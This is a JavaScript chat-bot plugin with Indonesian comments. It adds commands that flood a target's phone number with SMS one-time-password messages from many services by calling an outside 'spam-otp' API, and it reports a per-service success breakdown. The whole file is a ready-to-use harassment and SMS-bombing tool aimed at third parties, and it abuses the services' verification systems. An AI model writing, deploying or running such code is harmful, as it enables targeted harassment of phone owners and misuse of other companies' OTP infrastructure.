// cr: haimiya md kureza
// plugin: otpspam — banjiri nomor target dengan SMS OTP dari berbagai layanan
// command: .otpspam <nomor> — format 08xxx atau +62xxx
// enc mode: .otpspamenc <nomor> — nomor di-obfuscate di log output (privacy)

const BASE_URL = process.env.RCHV2_URL?.replace(/\/tools\/reactch$/, '') || 'https://vamxapi.my.id/api/v1'
const API_KEY  = process.env.RCHV2_API_KEY || ''

/** Mask nomor di output: 08123456789 → 0812****789 */
function maskNumber(num) {
  const s = String(num)
  if (s.length < 7) return s
  return s.slice(0, 4) + '****' + s.slice(-3)
}

/** Normalize nomor: 08xxx → +628xxx, +62xxx tetap */
function normalizeNumber(raw) {
  const s = raw.trim().replace(/\s+/g, '')
  if (s.startsWith('+')) return s
  if (s.startsWith('08')) return '+62' + s.slice(1)
  if (s.startsWith('62')) return '+' + s
  return s
}

async function spamOtp(target) {
  const key = API_KEY
  if (!key) throw new Error('RCHV2_API_KEY belum diset di .env')

  const res  = await fetch(`${BASE_URL}/tools/spam-otp?target=${encodeURIComponent(target)}`, {
    method:  'GET',
    headers: { 'x-api-key': key },
    signal:  AbortSignal.timeout(60_000)
  })

  const json = await res.json().catch(() => ({}))
  const ok   = json.success !== false && json.status !== false && json.status !== 'error' && res.ok
  if (!ok) throw new Error(json.message || json.msg || `HTTP ${res.status}`)

  // normalize result — API bisa kembalikan breakdown layanan
  const breakdown = json.results || json.data?.results || json.breakdown || null
  return { ok, message: json.message || json.msg || 'OTP berhasil dikirim.', breakdown }
}

let handler = async (m, { text, prefix, command, reply }) => {
  const p   = prefix || '.'
  const cmd = command || 'otpspam'
  const enc = cmd === 'otpspamenc'

  if (!text) {
    return reply(
      `❌ *Format Salah!*\n\n` +
      `Contoh:\n` +
      `> ${p}otpspam 08xxxxxxxxxx\n` +
      `> ${p}otpspamenc 08xxxxxxxxxx _(nomor disamarkan di output)_\n\n` +
      `📌 OTP dari berbagai layanan dikirim sekaligus ke nomor target.`
    )
  }

  const rawNum = text.trim().split(/\s+/)[0]
  if (!rawNum) return reply('❌ Nomor target wajib diisi.')

  const target = normalizeNumber(rawNum)
  const display = enc ? maskNumber(rawNum) : rawNum

  // validasi kasar — harus ada digit cukup
  if (!/^\+?\d{8,15}$/.test(target)) {
    return reply('❌ Format nomor tidak valid. Gunakan format 08xxx atau +62xxx.')
  }

  reply(
    `⏳ *Mengirim OTP Spam ke ${display}...*\n` +
    `${enc ? '🔒 Mode enc: nomor disamarkan di output log.\n' : ''}` +
    `📡 Menghubungi berbagai layanan OTP...`
  )

  try {
    const result = await spamOtp(target)

    let breakdownText = ''
    if (result.breakdown && typeof result.breakdown === 'object') {
      const lines = Object.entries(result.breakdown)
        .slice(0, 10)
        .map(([svc, r]) => {
          const ok   = r?.success === true || r?.status === true || r?.ok === true
          const msg  = r?.message || r?.msg || ''
          return `${ok ? '✅' : '❌'} ${svc}${msg ? ': ' + msg.slice(0, 40) : ''}`
        })
        .join('\n')
      if (lines) breakdownText = `\n\n📋 *Breakdown:*\n${lines}`
    }

    return reply(
      `✅ *OTP Spam Selesai*\n\n` +
      `📱 Target  : ${display}\n` +
      `💬 Status  : ${result.message}` +
      breakdownText
    )
  } catch (e) {
    return reply('❌ *Error:* ' + e.message)
  }
}

handler.command = ['otpspam', 'spamOTP', 'spamOtp', 'otpspamenc', 'spamotpenc']
handler.help    = ['otpspam <nomor>', 'otpspamenc <nomor>']
handler.tags    = ['tools']

export default handler
